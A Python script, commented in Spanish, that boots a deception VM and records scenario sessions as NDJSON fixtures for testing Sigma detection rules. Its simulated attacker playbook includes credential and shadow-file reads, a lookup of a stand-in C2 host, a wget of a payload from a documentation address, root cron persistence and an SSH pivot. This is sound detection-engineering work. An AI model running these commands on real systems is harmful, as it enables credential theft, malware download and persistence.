#!/usr/bin/env python3
"""Fase 4 · graba SESIONES REALES de la VM como NDJSON (la vista del host, tal cual la exporta sothostd) para que el CI de reglas las use.

Zircolite prueba cada regla Sigma contra «sesiones grabadas en NDJSON» (roadmap, Fase 4): no contra eventos escritos a mano, que solo prueban que uno sabe
escribir el evento que la regla espera.  Esto arranca la VM, ejecuta escenarios y guarda las lineas que cada uno produjo.

  fondo       el arranque y el operador logueado, sin atacante: lo que NO debe disparar nada
  benigno     programas corrientes (PE benigno de daVE, hello-dyn, CPython): el control negativo de las reglas
  sondeo      `dave cpuevade.exe`: un PE de la personalidad Windows que lee el TSC y consulta CPUID (kind 30)
  forkbomb    `fork-bomb` del operador: la antidos lo pone en nivel 2 (kind 15, 22)
  ssh         un atacante por SSH: reconocimiento y lectura del señuelo (kind 12)
  atacante    un atacante por SSH con un playbook realista: credenciales, descarga de una carga util, persistencia en cron y pivote lateral (kinds 4, 12, 23, 27)
  fantasma    un proceso de nivel 2 que NO es la shell interactiva hace fork(): el hijo es un fantasma (kind 31, synth)

Usage: tools/siem-record.py --bin host/sothostd/target/release/sothostd --profile host/profiles/lab.toml --out host/siem/fixtures [--only fantasma,...]
"""
import argparse, glob, importlib.util, json, os, re, shutil, socket, sys, tempfile, time

HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
from honey_ssh import HoneySession  # noqa: E402
_spec = importlib.util.spec_from_file_location("shdgate", os.path.join(HERE, "sothostd-gate.py"))
shd = importlib.util.module_from_spec(_spec); _spec.loader.exec_module(shd)


def info(m): print("INFO · " + m, flush=True)


def export_lines(state, inst):
    """Todas las lineas exportadas hasta ahora, en orden de `seq`."""
    out = []
    for f in sorted(glob.glob(os.path.join(state, inst, "export", "events-*.ndjson"))):
        for l in open(f, encoding="utf-8"):
            if l.strip():
                out.append(json.loads(l))
    out.sort(key=lambda e: e["unmapped"]["sotos"]["seq"])
    return out


def kinds(evs):
    c = {}
    for e in evs:
        k = e["unmapped"]["sot_kind"]; c[k] = c.get(k, 0) + 1
    return dict(sorted(c.items()))


class Rec:
    def __init__(self, state, inst, outdir):
        self.state, self.inst, self.outdir, self.last = state, inst, outdir, 0

    def settle(self, quiet=4, timeout=40):
        prev, since, end = -1, time.time(), time.time() + timeout
        while time.time() < end:
            n = len(export_lines(self.state, self.inst))
            if n != prev: prev, since = n, time.time()
            elif time.time() - since >= quiet: return
            time.sleep(1)

    def cut(self, name):
        """Guarda lo que llego desde el corte anterior como la sesion `name`."""
        self.settle()
        evs = [e for e in export_lines(self.state, self.inst) if e["unmapped"]["sotos"]["seq"] > self.last]
        if evs: self.last = evs[-1]["unmapped"]["sotos"]["seq"]
        path = os.path.join(self.outdir, f"{name}.ndjson")
        with open(path, "w", encoding="utf-8") as f:
            for e in evs: f.write(json.dumps(e, ensure_ascii=False, separators=(",", ":")) + "\n")
        info(f"sesion «{name}»: {len(evs)} eventos · tipos {kinds(evs)} -> {os.path.relpath(path, ROOT)}")
        return evs


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--bin", required=True); ap.add_argument("--profile", required=True); ap.add_argument("--out", required=True)
    ap.add_argument("--port", type=int, default=18690); ap.add_argument("--only", default="")
    ap.add_argument("--explore-ssh", default="", help="comandos de una sesion SSH separados por '||': por cada uno, que tipos de evento produjo")
    ap.add_argument("--explore", default="", help="comandos del operador separados por '||': los ejecuta y muestra lo que contesta la consola (para armar escenarios)")
    a = ap.parse_args()
    only = [x for x in a.only.split(",") if x]
    if not os.access("/dev/kvm", os.W_OK): print("SKIP · no hay /dev/kvm"); return 0
    os.makedirs(a.out, exist_ok=True)
    state = tempfile.mkdtemp(prefix="siem-rec.")
    with socket.socket() as s: s.bind(("127.0.0.1", 0)); ssh_port = s.getsockname()[1]
    text = open(a.profile).read().replace("../../build/images", os.path.join(ROOT, "build/images")).replace("input = false", "input = true").replace("host_port = 18022", f"host_port = {ssh_port}")
    prof = os.path.join(state, "p.toml"); open(prof, "w").write(text)
    inst = re.search(r'name = "([a-z0-9-]+)"', text).group(1)
    d = shd.Daemon(a.bin, prof, state, a.port, os.path.join(state, "d.log"))
    con = hs = None
    rec = Rec(state, inst, a.out)

    def want(n): return not only or n in only
    def op(cmd, wait=3): con.send((cmd + "\r").encode()); time.sleep(wait)

    def op_until(cmd, pattern, timeout=120):
        """Teclea `cmd` y espera a que APAREZCA `pattern` DESPUES (la shell del operador queda bloqueada mientras corre la caja que lanzo)."""
        mark = len(con.text()); con.send((cmd + "\r").encode())
        end = time.time() + timeout
        while time.time() < end:
            if pattern in con.text()[mark:]: time.sleep(2); return True
            time.sleep(0.5)
        info(f"AVISO · no aparecio {pattern!r} en {timeout} s tras `{cmd[:40]}`"); return False

    try:
        api = d.start()
        api.call("POST", "/api/v1/vm/start", {})
        shd.wait_guest(api, 120)
        con = shd.Console(a.port)
        assert con.wait_for("Contrasena", 240), "la consola no llego al login"; time.sleep(2)
        op(os.environ.get("SOTOS_OP_PW", "sotdeception"), 4)
        for _ in range(6): op("", 2)
        if a.explore_ssh:
            hs = HoneySession(ssh_port); assert hs.open(), "no abrio la sesion SSH"
            rec.settle(); rec.last = export_lines(state, inst)[-1]["unmapped"]["sotos"]["seq"]
            for cmd in a.explore_ssh.split("||"):
                hs.run(cmd, timeout=40); rec.settle(quiet=5)
                evs = [e for e in export_lines(state, inst) if e["unmapped"]["sotos"]["seq"] > rec.last]
                if evs: rec.last = evs[-1]["unmapped"]["sotos"]["seq"]
                probes = [(e["unmapped"]["probe_rdtsc"], e["unmapped"]["probe_cpuid"]) for e in evs if e["unmapped"]["sot_kind"] == 30]
                info(f"$ {cmd:34s} -> {len(evs):3d} eventos {kinds(evs)} sondeos={probes}")
                if os.environ.get("EXPLORE_DETAIL"):                  # el DETALLE de lo que no es ruido: de ahi salen los IoC
                    for e in evs:
                        k = e["unmapped"]["sot_kind"]
                        if k in (0, 1, 3, 19, 25, 26): continue
                        f = e.get("file", {}).get("path"); dst = e.get("dst_endpoint"); src = e.get("src_endpoint"); q = e.get("query", {}).get("hostname")
                        extra = {x: e["unmapped"][x] for x in ("old", "new", "target", "landed", "contained", "synth", "honeytoken") if x in e["unmapped"]}
                        print(f"        k={k:2d} pid={e['actor']['process']['pid']} conn={e['unmapped']['conn_id']} file={f!r} dst={dst} src={src} dns={q!r} {extra or ''} {e.get('finding_info',{}).get('title','')}", flush=True)
            return 0
        if a.explore:
            rec.settle(); evs0 = export_lines(state, inst); rec.last = evs0[-1]["unmapped"]["sotos"]["seq"] if evs0 else 0
            for cmd in a.explore.split("||"):
                if cmd.startswith("SSH:"):                         # SSH:id;ls  -> una sesion SSH corta
                    hs = HoneySession(ssh_port); assert hs.open(), "no abrio la sesion SSH"
                    for c in cmd[4:].split(";"): hs.run(c, timeout=30)
                    hs.close(); hs = None
                    info("sesion SSH hecha"); continue
                mark = len(con.text()); op(cmd, 1)
                time.sleep(float(os.environ.get("EXPLORE_WAIT", "6")))
                rec.settle(quiet=5)
                evs = [e for e in export_lines(state, inst) if e["unmapped"]["sotos"]["seq"] > rec.last]
                if evs: rec.last = evs[-1]["unmapped"]["sotos"]["seq"]
                probes = [(e["device"]["os"]["type_id"], e["unmapped"]["probe_rdtsc"], e["unmapped"]["probe_cpuid"]) for e in evs if e["unmapped"]["sot_kind"] == 30]
                info(f"$ {cmd:30s} -> {len(evs):3d} eventos {kinds(evs)} sondeos(os,rdtsc,cpuid)={probes}")
                if os.environ.get("EXPLORE_TEXT"): info(con.text()[mark:][-1200:])
            return 0
        rec.cut("fondo") if want("fondo") else rec.cut("_descartado")
        # El orden importa: el fork-bomb y los PEs agotan ranuras de sotbox y un fixture que se lanza despues ya no arranca; lo mas pesado va al final.
        if want("fantasma"):
            # `fork-synth` (src/test/sotOs-synth-fork): un fixture del operador que nace en NIVEL 2 y hace fork() tres veces.  Ni una sesion SSH ni la shell interactiva
            # (esas hacen fork REAL), asi que cada fork es un FANTASMA: pid positivo, ningun TCB detras.
            op_until("fork-synth", "resuming shell", 90)
            rec.cut("fantasma")
        if want("benigno"):
            # Control NEGATIVO de las reglas: programas corrientes de las dos personalidades.  Un PE benigno de daVE no produce ENV_PROBE; CPython al arrancar produce uno de
            # SOLO CPUID (0 rdtsc, 5 cpuid) porque cualquier runtime pregunta por CPUID para elegir instrucciones.  Ninguno de los dos es un sondeo.
            for cmd in ("dave banner.exe", "dave hello_syscall.exe", "hello-dyn", 'python "echo hi"'):
                op(cmd, 8); rec.settle(quiet=4, timeout=30)
            rec.cut("benigno")
        if want("sondeo"):
            op("dave cpuevade.exe", 10); rec.settle(quiet=4, timeout=30)
            rec.cut("sondeo")
        if want("ssh"):
            hs = HoneySession(ssh_port)
            assert hs.open(), "no abrio la sesion SSH"
            for c in ("id", "uname -a", "ls /", "cat /etc/passwd", "cat /etc/shadow", "ls /root"):
                hs.run(c, timeout=30)
            hs.close(); hs = None
            rec.cut("ssh")
        if want("atacante"):
            # El playbook de un atacante de verdad.  El pivote va AL FINAL: cambia la persona de la sesion (ssh deploy@10.0.4.12 aterriza en el segundo senuelo).  203.0.113.50 es una
            # direccion de DOCUMENTACION (RFC 5737): infraestructura de atacante ficticia, segura para publicar en MISP.
            time.sleep(8)                                    # el senuelo sirve UN shell por vez: que se libere el de la sesion anterior
            hs = HoneySession(ssh_port)
            assert hs.open(), "no abrio la sesion SSH del atacante"
            for c in ("id", "uname -a", "cat /root/.aws/credentials", "cat /etc/shadow", "nslookup evil-c2.example.net", "wget http://203.0.113.50/payload.sh -O /tmp/p.sh", "chmod +x /tmp/p.sh",
                      'echo "* * * * * root /tmp/p.sh" >> /etc/crontab', "ssh deploy@10.0.4.12 id"):
                hs.run(c, timeout=40)
            hs.close(); hs = None
            rec.cut("atacante")
        if only and "forkbomb" in only:                    # opcional: no lo necesita ninguna regla y, tras el resto, la VM ya no tiene ranuras para arrancarlo
            op("fork-bomb", 14); rec.cut("forkbomb")
    finally:
        for c in (hs, con):
            try:
                if c: c.close()
            except Exception: pass
        d.stop()
        try: os.kill(int(open(os.path.join(state, inst, "qemu.pid")).read()), 9)
        except Exception: pass
        time.sleep(1); shutil.rmtree(state, ignore_errors=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
